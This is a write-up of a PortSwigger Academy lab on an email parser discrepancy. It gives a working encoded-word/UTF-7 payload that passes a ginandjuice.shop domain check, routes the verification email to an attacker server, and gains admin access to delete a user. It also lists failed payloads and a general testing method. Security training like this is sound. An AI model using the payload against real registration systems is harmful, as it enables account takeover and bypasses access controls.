**Difficulty:** EXPERT  
**Category:** Business Logic Vulnerabilities / Parser Discrepancies  
**Lab:** PortSwigger Web Security Academy

---

## Lab Description

- This lab validates email addresses to prevent attackers from registering addresses from unauthorized domains.
    
- There is a **parser discrepancy** in the validation logic and the library used to parse email addresses.
    
- To solve the lab, exploit this flaw to register an account and delete the user `carlos`.
    

---

## Recon / Observation

When attempting to register with an email address from the Exploit Server:

```text
attacker@exploit-YOUR-LAB-ID.exploit-server.net
```

The application displays:

```text
Only emails with the ginandjuice.shop domain are allowed
```

The application therefore checks the email domain and only allows:

```text
ginandjuice.shop
```

This indicates that the email domain is being used as an **access-control / authorization condition**.

---

## Vulnerability

The application contains a **parser discrepancy** between:

1. The email validation logic.
    
2. The email parsing library used later by the application.
    

The important concept is:

```text
Same input
     |
     +----> Validation parser  → Interpretation A
     |
     +----> Email parser       → Interpretation B
```

If the validation logic sees:

```text
ginandjuice.shop
```

while the email library interprets the address differently, we can bypass the domain restriction.

---

## Failed Attempts

### 1. Quoted local-part

Tried:

```text
"attacker@ginandjuice.shop"@exploit-YOUR-LAB-ID.exploit-server.net
```

Result:

```text
Please enter an email address
```

The application's email validation rejected the syntax.

---

### 2. NULL byte

Tried:

```text
attacker@ginandjuice.shop%00@exploit-YOUR-LAB-ID.exploit-server.net
```

Result:

```text
Please enter an email address
```

The payload was also rejected by the email validation.

---

## Exploitation

The successful payload was:

```text
=?utf-7?q?attacker&AEA-exploit-YOUR-LAB-ID.exploit-server.net&ACA-?=@ginandjuice.shop
```

This payload uses **encoded-word syntax** together with **UTF-7 encoding** to create a discrepancy between how the validation logic and email parsing library interpret the address.

The important encoded values are:

```text
&AEA-
```

which represents:

```text
@
```

and:

```text
&ACA-
```

which represents:

```text
space
```

The application therefore does not interpret the email in exactly the same way at every stage.

---

## Why the Payload Works

The core idea is:

```text
Attacker-controlled email
        |
        v
Encoded representation
        |
        +----------------------+
        |                      |
        v                      v
Validation logic        Email parsing library
        |                      |
        v                      v
ginandjuice.shop        exploit-server.net
        |                      |
        v                      v
     ALLOWED             Verification email
```

The validation logic believes the email belongs to:

```text
ginandjuice.shop
```

so the registration is allowed.

However, the email parsing behavior causes the verification email to be delivered to the attacker-controlled **Exploit Server** domain.

This creates the required parser discrepancy.

---

## Verification

After registering with the successful payload:

```text
=?utf-7?q?attacker&AEA-exploit-YOUR-LAB-ID.exploit-server.net&ACA-?=@ginandjuice.shop
```

I received the account activation email on the **Exploit Server**.

I opened the activation link and successfully verified the account.

---

## Post-Exploitation

After activating the account:

1. Logged into the newly created account.
    
2. Accessed the **Admin Panel**.
    
3. Located the user:
    

```text
carlos
```

4. Deleted the account.
    

The lab was successfully solved.

---

## Attack Chain

```text
Email domain restriction
        |
        v
Parser discrepancy
        |
        v
Encoded-word + UTF-7 payload
        |
        v
Validation sees trusted domain
        |
        v
Registration allowed
        |
        v
Verification email reaches attacker
        |
        v
Account activation
        |
        v
Admin panel access
        |
        v
Delete carlos
```

---

## Key Takeaways

### 1. Never assume different components parse input identically

A security-sensitive value may pass through multiple parsers:

```text
Input
  ↓
Validator
  ↓
Framework
  ↓
Library
  ↓
Backend
```

Each component may interpret the same input differently.

---

### 2. Email addresses are more complicated than `user@domain`

Email specifications allow many different syntaxes and encoding mechanisms.

Interesting attack surfaces include:

```text
Quoted local-parts
Encoded-words
UTF-7
Unicode
Punycode
Escaping
Whitespace
Comments
```

---

### 3. Domain-based authorization can be dangerous

A check such as:

```text
if email_domain == "ginandjuice.shop":
    allow()
```

should not automatically be considered secure.

The important question is:

```text
Does every component agree on what the email domain actually is?
```

---

### 4. Parser discrepancies are a vulnerability class

The same concept appears in other vulnerabilities:

```text
HTTP Request Smuggling
URL parsing / SSRF
Path normalization
Unicode normalization
Email parsing
JSON parsing
```

The general pattern is:

```text
Security component
        ≠
Execution component
```

---

## Methodology

When testing parser discrepancy vulnerabilities:

```text
1. Identify security-sensitive structured input
2. Understand how the application validates it
3. Identify the parser/library used afterward
4. Test alternative representations
5. Test encoding and normalization
6. Compare the interpretations
7. Find a security-impacting discrepancy
8. Chain the result into the intended impact
```

For email parsing, useful areas to investigate include:

```text
Encoded-word
UTF-7
Unicode
Punycode
Quoted strings
Escaping
Comments
Whitespace
```

---

## Tools

- Burp Suite
    
- Burp Repeater
    
- Exploit Server
    
- Email client
    
- Hackvertor can be useful for encoding/decoding during research
    

---

## References

- PortSwigger Research — _Splitting the Email Atom_
    
- PortSwigger Web Security Academy — Email address parser discrepancies
    

---

## One-Line Summary

> **Exploit differences between email validation and email parsing to make the application accept an unauthorized domain while the underlying email parser routes the verification email to an attacker-controlled address.**